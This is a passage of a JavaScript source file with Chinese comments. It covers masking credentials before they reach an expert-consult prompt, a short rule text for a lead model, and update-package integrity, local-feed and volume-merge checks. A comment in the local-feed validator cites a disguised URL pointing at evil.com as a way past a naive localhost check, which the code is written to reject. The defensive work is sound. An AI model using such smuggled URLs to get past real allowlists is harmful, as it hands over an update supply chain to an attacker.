/** 本轮需求进入专家会诊前的上限(先脱敏,再截断) */
export const CONSULT_INPUT_TEXT_MAX = 1500
/** 最近上文最多带几条、每条最多多少字、整段最多多少字 */
export const CONSULT_RECENT_MAX_MSGS = 10
export const CONSULT_RECENT_MSG_MAX = 500
export const CONSULT_RECENT_MAX_CHARS = 3000
/** 敏感键名(归一为小写+下划线后):支持 snake/kebab 与 camelCase 前缀,含 Cookie 常见会话键 */
const CONSULT_SENSITIVE_KEY_RE = /^(?:[a-z0-9]+[_-])*(?:api[_-]?key|apikey|access[_-]?token|refresh[_-]?token|access[_-]?key|secret[_-]?key|private[_-]?key|client[_-]?secret|password|passphrase|passwd|pwd|authorization|sess_?data|session_?id|jsession_?id|phpsess_?id|bili_?jct|secret|token|cookie)$/
/** 键名归一(旧切法):小写/数字后接大写的驼峰边界、连续大写缩写后接大写+小写的边界插入下划线并转小写(DBPassword -> db_password),去掉前导下划线(self._token -> token),线性扫描避免正则回溯 */
function consultNormalizeKey(name) {
  let out = ""
  for (let i = 0; i < name.length; i++) {
    const c = name[i]
    if (i > 0 && c >= "A" && c <= "Z") {
      const p = name[i - 1]
      const n = name[i + 1]
      if ((p >= "a" && p <= "z") || (p >= "0" && p <= "9")) out += "_"
      else if (p >= "A" && p <= "Z" && n >= "a" && n <= "z") out += "_"
    }
    out += c
  }
  return out.toLowerCase().replace(/^_+/, "")
}
/** 键名归一(备用切法):连续大写缩写直接接小写关键字时在大小写边界补下划线(APIkey -> api_key、DBpassword -> db_password、APPsecret -> app_secret),与旧切法任一命中即算敏感 */
function consultNormalizeKeyAlt(name) {
  let out = ""
  for (let i = 0; i < name.length; i++) {
    const c = name[i]
    if (i > 0 && c >= "a" && c <= "z" && name[i - 1] >= "A" && name[i - 1] <= "Z") out += "_"
    out += c
  }
  return out.toLowerCase().replace(/^_+/, "")
}
/** 中文键「密码」(可带前导下划线) */
function consultIsChinesePwKey(name) {
  return name.replace(/^_+/, "") === "密码"
}
/** 键名是否敏感;中文键「密码」直接认;新旧两种切法任一命中即敏感 */
function consultIsSensitiveKey(name) {
  if (consultIsChinesePwKey(name)) return true
  return CONSULT_SENSITIVE_KEY_RE.test(consultNormalizeKey(name)) || CONSULT_SENSITIVE_KEY_RE.test(consultNormalizeKeyAlt(name))
}
/** max_token / max_tokens(含驼峰 maxToken/maxTokens)是上限字段,不按密钥脱敏 */
function consultIsMaxTokenKey(name) {
  return /^max_?tokens?$/.test(consultNormalizeKey(name)) || /^max_?tokens?$/.test(consultNormalizeKeyAlt(name))
}
/** Cookie / Set-Cookie 键:带引号字典写法整值隐去,未加引号只在值含 key=value 时整值隐去(普通文本不误伤) */
function consultIsCookieKey(name) {
  return /^(?:set[_-]?)?cookie$/.test(consultNormalizeKey(name)) || /^(?:set[_-]?)?cookie$/.test(consultNormalizeKeyAlt(name))
}
/** 未加引号的值只有明确的已知安全代码表达式才保留原样(get_*()/load_*() 无参 getter、os.getenv(...)、
 *  os.environ.get(...)/os.environ[...]、process.env.X、可选 await/括号包裹);其余分不清是代码还是凭据时按值隐去。
 *  开头写成 \(*(?:await\s+\(*)? 而不是两个相邻的 \(*,避免超长 ( 串上的平方级回溯;仍只放行最多一个 await */
const CONSULT_SAFE_CODE_RE = /^\(*(?:await\s+\(*)?(?:(?:get|load)_[A-Za-z0-9_$]*\s*\(\s*\)(?![A-Za-z0-9_$])|os\.getenv\s*\(|os\.environ(?:\[|\.get\s*\(|(?![A-Za-z0-9_$]))|process\.env(?:\.|\[|(?![A-Za-z0-9_$])))/
function consultIsCodeValue(expr) {
  return CONSULT_SAFE_CODE_RE.test(expr)
}
/** 值开头可能被中文引号/括号包着(密码：“Abc123456”、「」『』【】《》（）‘’):这些外层符号保留,只隐去里面的 ASCII 段 */
const CONSULT_WRAP_OPENERS = "“「『【《（‘"
/** 受限模式(中文键「密码」或全角冒号):跳过值开头的中文引号/括号后,只隐去其后的 ASCII 前缀,遇中文/中文标点停;已是占位符或非 ASCII 开头则不动 */
function consultMaskAsciiPrefix(val) {
  let i = 0
  while (i < val.length && CONSULT_WRAP_OPENERS.includes(val[i])) i++
  const wrap = val.slice(0, i)
  const rest = val.slice(i)
  if (rest.startsWith(CONSULT_SECRET_MASK)) return null
  let j = 0
  while (j < rest.length && rest.charCodeAt(j) < 0x80) j++
  if (j === 0) return null
  return wrap + CONSULT_SECRET_MASK + rest.slice(j)
}
/** 把关键字里的字母转成大小写都认的字符类(不用 i 标志,避免影响驼峰边界的 [A-Z]/[a-z]) */
function consultKeyCi(word) {
  return word.replace(/[a-z]/g, (c) => `[${c}${c.toUpperCase()}]`)
}
const CONSULT_KEY_WORDS = [
  "api[_-]?key", "apikey", "access[_-]?token", "refresh[_-]?token",
  "access[_-]?key", "secret[_-]?key", "private[_-]?key", "client[_-]?secret",
  "password", "passphrase", "passwd", "pwd", "authorization",
  "sess_?data", "session_?id", "jsession_?id", "phpsess_?id", "bili_?jct",
  "secret", "token", "cookie", "密码",
]
const CONSULT_KEY_ALT = CONSULT_KEY_WORDS.map(consultKeyCi).join("|")
// 关键字全小写写法:只给「全大写前缀直接接小写关键字」(DBpassword/BOTtoken 等)用;MYapiKey 这类全大写前缀+驼峰关键字不按敏感键匹配,避免吞掉值里的敏感键值
const CONSULT_KEY_LOWER_ALT = CONSULT_KEY_WORDS.join("|")
// 键名只匹配敏感键(snake/kebab 前缀 + 驼峰/连续大写缩写前缀 + 可选前导下划线 + 关键字),普通键值不会被匹配吃掉,避免漏掉其后的敏感键。
// 前导边界排除字母数字/下划线/连字符/反斜杠;连字符单独用 lookbehind 放行(--password 仍脱敏,a-a- 串不反复回溯)。
const CONSULT_KEY_LEAD = String.raw`(^|[^A-Za-z0-9_\\-]|(?<![A-Za-z0-9_])-)`
const CONSULT_KEY = String.raw`_*(?:(?:[A-Za-z0-9]+[_-])*(?:[A-Z]?[a-z0-9]+(?=[A-Z])|[A-Z]+(?=[A-Z][a-z]))*)(?:[A-Z]+(?=${CONSULT_KEY_LOWER_ALT}))?(?:${CONSULT_KEY_ALT})`
// 键值写法(JSON/YAML/赋值/转义 JSON):键名可带引号(含转义 \",也支持多重转义),分隔符支持 : = 全角冒号,
// 值支持双引号/单引号/转义引号(1 个或多个反斜杠)/未加引号。前缀量词与关键字分段固定,避免超长连续字母串/「a-」串上的二次方回溯。
const CONSULT_KV_RE = new RegExp(
  CONSULT_KEY_LEAD +
  String.raw`((?:\\*["'])?)` +
  `(${CONSULT_KEY})` +
  String.raw`(\2)` +
  String.raw`([ \t]*[:=：][ \t]*)` +
  String.raw`(?:"([^"\r\n]+)"|'([^'\r\n]+)'|(\\+)"([^"\r\n]+)\8"|(\\+)'([^'\r\n]+)\10'|([^\s"',;}\]&]+))`,
  "g",
)
// 引号没合上的尾巴(常见于上游截断):键值同 CONSULT_KV_RE,到行尾。
// 单双引号拆成两条规则且值里不允许出现同种引号:前面已闭合的敏感键不会一路吞到行尾,后面被截断的敏感值仍能被扫描到。
const CONSULT_UNCLOSED_DQ_RE = new RegExp(
  CONSULT_KEY_LEAD +
  String.raw`((?:\\*["'])?)` +
  `(${CONSULT_KEY})` +
  String.raw`(\2)` +
  String.raw`([ \t]*[:=：][ \t]*)` +
  String.raw`(\\*")([^"\r\n]*)$`,
  "gm",
)
const CONSULT_UNCLOSED_SQ_RE = new RegExp(
  CONSULT_KEY_LEAD +
  String.raw`((?:\\*["'])?)` +
  `(${CONSULT_KEY})` +
  String.raw`(\2)` +
  String.raw`([ \t]*[:=：][ \t]*)` +
  String.raw`(\\*')([^'\r\n]*)$`,
  "gm",
)
// Cookie / Set-Cookie 头整值(到行尾)
const CONSULT_COOKIE_RE = /(^|[^A-Za-z0-9_"'])((?:set-)?cookie)([ \t]*[:=：][ \t]*)([^\r\n]+)/gim
/** 逐段替换;回调返回 {skipCut:n} 表示这个键名不处理:只保留到值前一个字符,并从那里继续扫描,避免非敏感/上限键把值里的敏感键值整段吞掉 */
function consultReplaceScanValues(str, re, replacer) {
  re.lastIndex = 0
  let out = ""
  let last = 0
  let m
  while ((m = re.exec(str)) !== null) {
    const res = replacer(...m, m.index, str)
    if (res && typeof res === "object" && res.skipCut > 0) {
      const cut = m.index + res.skipCut
      out += str.slice(last, cut)
      last = cut
      re.lastIndex = cut
      continue
    }
    out += str.slice(last, m.index) + res
    last = m.index + m[0].length
    re.lastIndex = last
  }
  out += str.slice(last)
  return out
}
/**
 * 会诊专用脱敏(独立规则,不依赖、不混用 sandbox-events 的部署脱敏)。非字符串原样返回,幂等。
 * 覆盖:网址里的「用户名:密码@」、网址查询参数里的 token/key 等、Bearer、Authorization、
 * api-key 类头、sk-/ghp_ 等密钥、PEM 私钥块、Cookie/Set-Cookie 头、常见会话键、
 * JSON/YAML/赋值/转义 JSON 写法的敏感键(含驼峰键名、全角冒号、中文键「密码」)。
 * 顺序固定:先换整段凭据,再换单个令牌,最后处理键值;换完的占位再跑一遍不变。
 */
export function maskConsultSecrets(text) {
  if (typeof text !== "string") return text
  const U = CONSULT_SECRET_MASK
  const pre = text
    // 网址 userinfo:scheme 前要求边界(排除 scheme 字符),避免超长字母串上从每个位置反复回溯
    .replace(/(^|[^A-Za-z0-9+.\-])([A-Za-z][A-Za-z0-9+.\-]*:\/\/)([^\s/]+)@/g, `$1$2${U}@`)
    .replace(/([?&])((?:access_token|api_key|apikey|api[-_]?key|sig|signature|token|key|secret|password|passwd|pwd))=([^&\s"'#]*)/gi, `$1$2=${U}`)
    .replace(/\bBearer\s+[A-Za-z0-9._~+\/-]{8,}=*/gi, `Bearer ${U}`)
    .replace(/\b(authorization)(\s*[:=]\s*)([^\r\n,;]+)/gi, `$1$2${U}`)
    .replace(/(^|[^A-Za-z])(x-api-key|api-key|apikey)(\s*[:=]\s*)(["']?)([^\s"',;]+)\4/gi, `$1$2$3$4${U}$4`)
    .replace(/\bsk-[A-Za-z0-9_\-]{6,}/g, U)
    .replace(/\b(gh[pousr]_[A-Za-z0-9]{8,}|github_pat_[A-Za-z0-9_]{12,})/g, U)
    .replace(/-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?(-----END [A-Z ]*PRIVATE KEY-----|$)/gi, U)
    // Cookie / Set-Cookie 头:含 key=value 时整个头值换到行尾(不吞后续行);不含 = 的普通文本不误伤;全角冒号同 1A 只隐去 ASCII 前缀
    .replace(CONSULT_COOKIE_RE, (m, lead, name, sep, value) => {
      if (!value.includes("=")) return m
      if (sep.includes("：")) {
        const p = consultMaskAsciiPrefix(value)
        return p === null ? m : `${lead}${name}${sep}${p}`
      }
      return `${lead}${name}${sep}${U}`
    })
  // JSON / YAML / 赋值写法:敏感键名(可带引号/转义引号)后接 : = 或全角冒号,值为带引号或不带引号的单个值。
  // 只认明确的敏感键名(含 *_API_KEY / *_PASSWORD / *_TOKEN 与驼峰 appSecret/botToken、缩写 DBPassword/GHToken 等),不误伤 key/public_key/sort_key/max_tokens。
  const afterKv = consultReplaceScanValues(pre, CONSULT_KV_RE, (m, lead, q, name, _qc, eq, dq, sq, edqBs, edq, esqBs, esq, uq, offset, str) => {
        if (!consultIsSensitiveKey(name) || consultIsMaxTokenKey(name)) {
          return { skipCut: lead.length + q.length + name.length + q.length + eq.length - 1 }
        }
        const head = `${lead}${q}${name}${q}${eq}`
        // 中文键「密码」或全角冒号:只隐去 ASCII 值,遇中文/中文标点停,避免把整句中文误伤
        const asciiOnly = consultIsChinesePwKey(name) || eq.includes("：")
        if (dq !== undefined) {
          if (asciiOnly) {
            const p = consultMaskAsciiPrefix(dq)
            return p === null ? m : `${head}"${p}"`
          }
          return `${head}"${U}"`
        }
        if (sq !== undefined) {
          if (asciiOnly) {
            const p = consultMaskAsciiPrefix(sq)
            return p === null ? m : `${head}'${p}'`
          }
          return `${head}'${U}'`
        }
        if (edq !== undefined) {
          if (asciiOnly) {
            const p = consultMaskAsciiPrefix(edq)
            return p === null ? m : `${head}${edqBs}"${p}${edqBs}"`
          }
          return `${head}${edqBs}"${U}${edqBs}"`
        }
        if (esq !== undefined) {
          if (asciiOnly) {
            const p = consultMaskAsciiPrefix(esq)
            return p === null ? m : `${head}${esqBs}'${p}${esqBs}'`
          }
          return `${head}${esqBs}'${U}${esqBs}'`
        }
        // 未加引号的 Cookie/Set-Cookie:只在值含 key=value 时整值隐去(普通文本不误伤)
        if (consultIsCookieKey(name)) return uq.includes("=") ? `${head}${U}` : m
        const tail = str.slice(offset + m.length, offset + m.length + 256)
        // 值只剩反斜杠、后随引号(转义 JSON 被截断):交给 CONSULT_UNCLOSED_* 按未闭合引号处理,避免只吃掉反斜杠漏明文
        if (/^\\+$/.test(uq) && /^["']/.test(tail)) return m
        // 未加引号的值:只有明确的已知安全代码表达式保留原样,其余(分不清是代码还是凭据)一律按值隐去
        if (consultIsCodeValue(uq + tail)) return m
        if (asciiOnly) {
          const p = consultMaskAsciiPrefix(uq)
          return p === null ? m : `${head}${p}`
        }
        return `${head}${U}`
      })
  // 引号没合上的尾巴(常见于上游截断):单双引号分开,从开引号后到行尾整段换掉;引号合上了的不动
  const afterDq = consultReplaceScanValues(afterKv, CONSULT_UNCLOSED_DQ_RE, (m, lead, q, name, _qc, eq, oq, rest) => {
        if (!consultIsSensitiveKey(name) || consultIsMaxTokenKey(name)) {
          return { skipCut: lead.length + q.length + name.length + q.length + eq.length - 1 }
        }
        const head = `${lead}${q}${name}${q}${eq}${oq}`
        if (consultIsChinesePwKey(name) || eq.includes("：")) {
          const p = consultMaskAsciiPrefix(rest)
          return p === null ? m : `${head}${p}`
        }
        return `${head}${U}`
      })
  return consultReplaceScanValues(afterDq, CONSULT_UNCLOSED_SQ_RE, (m, lead, q, name, _qc, eq, oq, rest) => {
        if (!consultIsSensitiveKey(name) || consultIsMaxTokenKey(name)) {
          return { skipCut: lead.length + q.length + name.length + q.length + eq.length - 1 }
        }
        const head = `${lead}${q}${name}${q}${eq}${oq}`
        if (consultIsChinesePwKey(name) || eq.includes("：")) {
          const p = consultMaskAsciiPrefix(rest)
          return p === null ? m : `${head}${p}`
        }
        return `${head}${U}`
      })
}
function consultPositiveInt(v, fallback) {
  const n = Number(v)
  return Number.isFinite(n) && n > 0 ? Math.floor(n) : fallback
}
/** 截断标记(计入上限):头尾都保留,中间标明省略 */
const CONSULT_OMIT_MARK = "…省略…"
function consultClip(s, max) {
  const cap = consultPositiveInt(max, 0)
  if (cap <= 0) return ""
  const str = String(s == null ? "" : s)
  if (str.length <= cap) return str
  // 上限连省略标记都放不下时退回头部截断,保证极端参数下仍不超过上限
  if (cap <= CONSULT_OMIT_MARK.length) return str.slice(0, cap)
  const rest = cap - CONSULT_OMIT_MARK.length
  const head = Math.floor(rest * 0.6)
  const tail = rest - head
  return str.slice(0, head) + CONSULT_OMIT_MARK + str.slice(str.length - tail)
}
/**
 * 会诊输入统一处理(3-2):先脱敏,再按上限截断;本轮需求与最近上文分别设上限。
 * 支持 buildConsultInput({text, recent, limits}) 或 buildConsultInput(text, recent, limits)。
 * @param input {text, recent, limits} 或本轮用户需求字符串
 * @param recentArg 此前往来:s.messages 这样的消息数组(自动排除 notice 与空 content),或已拼好的字符串
 * @param limitsArg 可覆盖 {text/maxText, maxMsgs/recentMsgs, msgChars/recentMsgChars, recentChars/maxRecentChars}
 * @returns {{text:string, recent:string, recentText:string}} 处理后的本轮需求与最近上文
 */
export function buildConsultInput(input, recentArg, limitsArg) {
  let text, recent, limits
  if (input && typeof input === "object" && !Array.isArray(input)) {
    text = input.text
    recent = input.recent
    limits = input.limits
  } else {
    text = input
    recent = recentArg
    limits = limitsArg
  }
  const lim = limits && typeof limits === "object" ? limits : {}
  const maxText = consultPositiveInt(lim.text ?? lim.maxText ?? lim.textMax, CONSULT_INPUT_TEXT_MAX)
  const maxMsgs = consultPositiveInt(lim.maxMsgs ?? lim.recentMsgs ?? lim.recentMaxMsgs, CONSULT_RECENT_MAX_MSGS)
  const maxMsgChars = consultPositiveInt(lim.msgChars ?? lim.recentMsgChars ?? lim.recentMsgMax, CONSULT_RECENT_MSG_MAX)
  const maxRecentChars = consultPositiveInt(lim.recentChars ?? lim.maxRecentChars ?? lim.recentMaxChars, CONSULT_RECENT_MAX_CHARS)
  const maskedText = maskConsultSecrets(String(text == null ? "" : text))
  const outText = consultClip(maskedText, maxText)
  let outRecent = ""
  if (typeof recent === "string") {
    const masked = maskConsultSecrets(recent)
    outRecent = consultClip(masked, maxRecentChars)
  } else {
    const arr = Array.isArray(recent) ? recent : (recent && typeof recent === "object" ? [recent] : [])
    const usable = arr
      .filter((m) => {
        if (!m || typeof m !== "object" || m.notice) return false
        if (typeof m.content === "string" && m.content.trim()) return true
        // 3B:上一轮失败时消息可能只有 error/rawError、content 为空,也要把脱敏后的失败摘要带进上文
        if (m.role === "user") return false
        return !!(String(m.error || "").trim() || String(m.rawError || "").trim())
      })
      .slice(-maxMsgs)
    const lines = usable.map((m) => {
      if (typeof m.content === "string" && m.content.trim()) {
        const masked = maskConsultSecrets(m.content)
        const flat = masked.replace(/\s+/g, " ").trim()
        return (m.role === "user" ? "用户" : "助手") + ":" + consultClip(flat, maxMsgChars)
      }
      const rawErr = String(m.error || "").trim() || String(m.rawError || "").trim()
      const masked = maskConsultSecrets(rawErr)
      const flat = masked.replace(/\s+/g, " ").trim()
      return "助手:(上一轮失败) " + consultClip(flat, maxMsgChars)
    })
    // 从最新一条往前拼:总长超上限时丢掉较早的整条,不把任何一条切出半截(脱敏已在前面做完)
    for (let i = lines.length - 1; i >= 0; i--) {
      const line = lines[i]
      if (!outRecent) {
        outRecent = consultClip(line, maxRecentChars)
        if (outRecent.length >= maxRecentChars) break
      } else {
        if (outRecent.length + 1 + line.length > maxRecentChars) break
        outRecent = line + "\n" + outRecent
      }
    }
  }
  return { text: outText, recent: outRecent, recentText: outRecent }
}

/** 专家会诊时注入主理人的工坊专用短文本(3-4):替代原先从主理人文档抽取的「团队总原则」 */
export const WORKSHOP_INJECTION_TEXT = [
  "【工坊专用规则(专家会诊时生效)】",
  "- 意见仅供参考:专家意见只供你参考,是否采纳由你判断;有冲突时以工坊规则为准。",
  "- 工坊规则优先:工坊规则(rules.json 的 R/W 与工坊页面硬规则)优先于专家意见和 forge 文档。",
  "- 本轮不套用 forge 门禁(即不套用 forge 的编制和门禁:forge-roles、forge-contract-gate 等),只做专家会诊:由你汇总答复,不搞专家互相对话。",
  "- 对用户说大白话:先说结论,短句列表,不念术语,不复述专家原文。",
].join("\n")


// ---------- 更新包完整性校验(纯逻辑,便于单测;调用方 wb-studio.mjs downloadFrom) ----------
// 发布脚本把整包 SHA256 写进双端 release 说明的「## 校验」段(- SHA256:`HEX`),
// GitHub 资产另有 digest 字段;两边都取一遍,谁有用谁。
export function expectedSha256(src) {
  const assets = (src && src.assets) || []
  // v1.2.94:程序更新包(瘦身包)是单文件 .zip,码云上的附件没有 digest,而发布说明正文里的 SHA256 是 Setup.exe 的。
  // 对瘦身源只认资产自带的 digest/sha256,绝不回退正文(否则会把 Setup.exe 的正文哈希当成瘦身包的声明,
  // 与签名清单里的 slim.sha256 冲突,planUpdateTarget 会直接拒装);拿不到就返回空串,由签名清单兜底。
  const picked = pickReleaseAsset(assets)
  const pickedName = String((picked && picked.name) || "")
  const firstName = String((assets[0] && assets[0].name) || "")
  if (pickedName === SLIM_UPDATE_NAME || firstName === SLIM_UPDATE_NAME) {
    for (const a of assets) {
      if (String((a && a.name) || "") !== SLIM_UPDATE_NAME) continue
      for (const raw of [a && a.digest, a && a.sha256]) {
        const m = String(raw || "").match(/([0-9a-f]{64})/i)
        if (m) return m[1].toLowerCase()
      }
    }
    return ""
  }
  // 资产里的校验值只认「这次真的会下载的那一份」,挑法和 resolveReleaseSources 是同一套(pickReleaseAsset)。
  // 同一个 release 以后会同时挂 Windows 与 Linux 的包:按「谁排前面用谁」的话,别的平台的包排在前头就会拿它的哈希去和
  // 签名清单比,明明对得上也判成对不上。挑不出目标资产时(分卷、没有名字的自制源)照老规矩:本平台的资产里谁带校验值用谁;
  // 都没有再退回正文的「## 校验」段
  const candidates = picked ? [picked] : assets.filter((a) => a && !isOtherPlatformAsset(a.name))
  for (const a of candidates) {
    for (const raw of [a && a.digest, a && a.sha256]) {
      const m = String(raw || "").match(/([0-9a-f]{64})/i)
      if (m) return m[1].toLowerCase()
    }
  }
  const notes = String((src && src.notes) || "")
  const m = notes.match(/SHA256[^0-9a-f]{0,16}([0-9a-f]{64})/i)
  return m ? m[1].toLowerCase() : ""
}

// 测试/离线更新源 WB_UPDATE_FEED 的准入:只允许本机。
// 这个环境变量等于「换个地方下包」,写成公网地址就等于把自动更新的供应链交出去,
// 所以只认 file: 与 127.0.0.1/localhost/[::1](开发者本机自测用)。
export function isLocalUpdateFeed(url) {
  const raw = String(url || "").trim()
  if (!raw) return false
  if (/^file:/i.test(raw)) return true
  // 用 URL 解析而不是正则:正则容易被 http://127.0.0.1:80@evil.com/ 这种「假本机真远端」的写法绕过
  let u = null
  try { u = new URL(raw) } catch { return false }
  if (u.protocol !== "http:" && u.protocol !== "https:") return false
  if (u.username || u.password) return false
  const h = String(u.hostname || "").toLowerCase().replace(/^\[|\]$/g, "")
  if (h === "localhost" || h === "::1" || h === "0:0:0:0:0:0:0:1") return true
  // 127/8 整段都是回环,但必须按 IPv4 四段数值判断:只看 ^127\. 前缀会把 127.evil.com、
  // 127.0.0.1.evil.com 这类公网域名误判成本机源,绕过 WB_UPDATE_FEED 只允许本机的准入
  const m = h.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/)
  if (!m) return false
  const octets = m.slice(1, 5).map(Number)
  if (octets.some((n) => !Number.isInteger(n) || n < 0 || n > 255)) return false
  return octets[0] === 127
}

// ---------- 更新资产挑选(纯逻辑,便于单测;调用方 wb-studio.mjs resolveReleaseSources) ----------
// 同一个 release 以后会同时放 Windows 与 Linux 两个平台的包。资产名里带这些字样的一律不选:
// 客户端「zip 优先」,名字里带 workshop 的 Linux zip 会被它第一个选中,随后签名清单里的资产名对不上 →
// 判「清单不可信」→ 现有 Windows 用户反而更新不了。Linux 首装包是 .tar.gz,两边的正则本来就不认;
// 这一道挡的是「万一哪天出了 zip」和分卷(.partN)
const OTHER_PLATFORM_RE = /linux|darwin|macos|arm64|aarch64/i

/** 这份资产是不是别的平台/架构的包(只看名字)。 */
export function isOtherPlatformAsset(name) {
  return OTHER_PLATFORM_RE.test(String(name || ""))
}

/** 从一个 release 的资产里挑要装的那一份:优先绿色包 zip(解压即更新),没有 zip 再用自解压 exe,
 *  别的平台/架构的包跳过。挑不到返回 undefined。GitHub 与码云两个通道共用(以前两处各写一遍)。 */
export function pickReleaseAsset(assets) {
  const mine = (Array.isArray(assets) ? assets : []).filter((a) => a && !isOtherPlatformAsset(a.name))
  const zip = mine.find((a) => /\.zip$/i.test(a.name) && /payload|setup|workshop/i.test(a.name))
  return zip || mine.find((a) => /\.exe$/i.test(a.name))
}

// ---------- 码云分卷(v1.2.90 起;纯逻辑,便于单测;调用方 wb-studio.mjs resolveReleaseSources / manifestTrust / downloadFrom) ----------
// 码云单个附件有上限(100 MB),v1.2.89 起的安装包放不进去。发布端把 Setup.exe 按字节顺序切成几卷上传,名字是
// 「整包名.part1」「.part2」…(安装器插件认的也是这个写法);客户端按卷号下齐、原样拼回整包,再拿签名清单里的
// SHA256 核对拼出来的整包 —— 清单记的始终是整包的资产名与字节数,分卷没有自己的清单字段。
export const SETUP_EXE_NAME = "N.E.K.O.PluginWorkshop-Setup.exe"
// 程序更新包(瘦身包,v1.2.94 起):只含程序本体,约 40 MB,与 Setup.exe 内的 payload.zip 逐字节相同。
// 名字特意不命中已发布老客户端挑绿色包的正则(payload|setup|workshop),也不命中平台正则,老客户端看不到它;
// 与 release_tls.SLIM_UPDATE_NAME / update_sign.cjs / publish_release.py / check_release_state.py 是同一个字面量。
export const SLIM_UPDATE_NAME = "N.E.K.O.Workbench-Update.zip"

/** 从一个 release 的资产里认出「整包 name 的分卷」,按卷号排好返回;认不出返回 null。
 *  卷号必须从 1 起、连续、不重复:少一卷、跳号、重名都算认不出(拿一组建得不对的卷去拼,只会拼出一个过不了校验的整包)。 */
export function volumeSet(assets, name) {
  const whole = String(name || "")
  if (!whole) return null
  const re = new RegExp("^" + whole.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + "\\.part(\\d+)$")
  const found = []
  for (const a of Array.isArray(assets) ? assets : []) {
    const m = String((a && a.name) || "").match(re)
    if (m) found.push({ a, no: Number(m[1]) })
  }
  // 只有一卷不叫分卷:装得下的时候发布端放的就是整包,不叫 .partN
  if (found.length < 2) return null
  found.sort((x, y) => x.no - y.no)
  if (found.some((x, i) => x.no !== i + 1)) return null
  return found.map((x) => x.a)
}

/** 分卷源核清单用的「整包」:名字是整包名,体积是各卷之和。只要有一卷接口没报体积(码云 latest 接口的常态),合计就不可信,
 *  记 0 —— verifyUpdateManifest 对 0 不核体积,完整性靠拼出来的整包过 SHA256。 */
export function wholeOfVolumes(vols, name) {
  const sizes = (Array.isArray(vols) ? vols : []).map((a) => Number(a && a.size) || 0)
  return { name: String(name || ""), size: sizes.length && sizes.every((s) => s > 0) ? sizes.reduce((x, y) => x + y, 0) : 0 }
}

/** 把几卷按顺序拼成一个文件(分卷只是按字节顺序切开的,原样接回去就是整包)。
 *  写流上必须挂 error 监听:磁盘满/文件被占用时 createWriteStream 的 error 是异步事件,
 *  没人接就是未捕获异常(整个工坊进程崩掉)或 Promise 永远不落定;这里让它随 Promise 一起 reject。 */
export async function concatFiles(parts, dest) {
  const fs = require("node:fs")
  const out = fs.createWriteStream(dest)
  let outErr = null
  let failOut = null
  const outFailed = new Promise((_, rej) => { failOut = rej })
  outFailed.catch(() => {}) // 出错时先由 race 接住;这一条防「事件比 race 晚到」造成 unhandled rejection
  out.on("error", (e) => { outErr = e; if (failOut) failOut(e) })
  const ended = () => new Promise((res, rej) => {
    let done = false
    const finish = (err) => { if (done) return; done = true; err ? rej(err) : res() }
    try {
      out.end((err) => finish(err || outErr || null))
    } catch (e) { finish(e) }
  })
  try {
    for (const p of parts) {
      if (outErr) throw outErr
      await Promise.race([
        new Promise((res, rej) => {
          const rs = fs.createReadStream(p)
          rs.on("error", rej)
          rs.on("end", res)
          rs.pipe(out, { end: false })
        }),
        outFailed,
      ])
    }
    if (outErr) throw outErr
    await Promise.race([ended(), outFailed])
  } catch (e) {
    try { out.destroy() } catch {}
    throw e
  }
}

/** 目标目录所在磁盘还剩多少字节(bavail * bsize);查不出来(老 Node/Bun 没有 statfsSync、目录不在)返回 -1。 */
export function freeDiskBytes(dir, fsImpl = require("node:fs")) {
  try {
    if (typeof fsImpl.statfsSync !== "function") return -1
    const st = fsImpl.statfsSync(dir)
    const blocks = Number(st && (st.bavail ?? st.bfree))
    const bsize = Number(st && (st.bsize || st.frsize || 0))
    const n = blocks * bsize
    return Number.isFinite(n) && n >= 0 ? n : -1
  } catch { return -1 }
}

/** 分卷合并前的空间检查:各卷已经下到盘上,再写一份同样大的整包(盘上峰值约 2 倍包体,~460MB 级),
 *  接着解包/安装还要一份空间,所以要求此刻剩余空间 >= 2 * 包体。空间够或查不出来(返回 -1)时返回空串。 */
export function volumeMergeSpaceProblem(totalBytes, freeBytes) {
  const total = Number(totalBytes) || 0
  const free = Number(freeBytes)
  if (!(total > 0) || !(free >= 0)) return ""
  const need = total * 2
  if (free >= need) return ""
  const mb = (n) => (n / (1024 * 1024)).toFixed(1)
  return "磁盘空间不足:合并分卷并解包约需 " + mb(need) + " MB,当前可用 " + mb(free) +
    " MB。请先清理磁盘,再重试更新"
}

/**
 * 渠道带着签名清单却核不上时,这个渠道该怎么处理(调用方 wb-studio.mjs manifestTrust)。返回:
 *   ""      没有问题;
 *   "drop"  只是「这组分卷的体积与清单对不上」(残卷、多卷、传重了):清单本身没问题,是这组卷不能用,
 *           这一趟不用这个渠道即可 —— 不能因此把 GitHub 那边也拒掉;
 *   "fatal" 清单本身不可信(签名、算法、版本、资产名有问题),必须整体拒装,不退化成「靠双渠道互证」放行(issue #3)。
 * 只有分卷源(带 whole)才有 drop:单文件源的体积对不上,说明渠道声明要下的不是清单签的那一份,照旧硬拒。
 */
export function manifestMismatch(source, r) {
  if (!r || r.ok) return ""
  if (source && source.whole && r.code === "size") return "drop"
  // 瘦身轨道:清单里没有 slim 声明或 slim 资产名对不上,只是这条轨道不可用(回退同一张清单顶层的完整包)
  if (source && source.track === "slim" && r.code === "slim-unavailable") return "drop"
  return "fatal"
}

// 瘦身包只在运行环境对得上时使用(解压覆盖不走 install.cmd 的 :engine / :corpus_refresh / :git 补齐与刷新)。
// 判定口径与安装器 install.cmd 一致:引擎只看 _engine\opencode-cli.exe 存在且 >= 104857600 字节(从不写引擎标记);
// git 与 forge 各自比对 .neko-bundled 标记(install.cmd 用 echo 写 CRLF,unpack_xz.py 写 LF,trim 后不分大小写比较)。
// probe: { bun, py, engineBytes, corpus, gitMarker, forgeMarker };返回阻塞原因数组,空数组 = 可以用瘦身包。
export const ENGINE_MIN_BYTES = 104857600
export function slimInstallBlockers(slim, probe) {
  const reasons = []
  const p = probe || {}
  const ex = (slim && slim.extras) || (slim && slim.slim && slim.slim.extras) || null
  if (!ex || typeof ex !== "object") {
    reasons.push("更新清单缺少 slim.extras 运行环境登记")
  }
  if (!p.bun || !p.py) reasons.push("缺少运行时(_bin/bun.exe 与 _py/python.exe)")
  if (!(Number(p.engineBytes) >= ENGINE_MIN_BYTES)) reasons.push("OpenCode 引擎(_engine/opencode-cli.exe)缺失或小于 100 MB")
  if (!p.corpus) reasons.push("缺少市场语料 market-corpus")
  if (ex) {
    const norm = (v) => String(v || "").trim().toLowerCase()
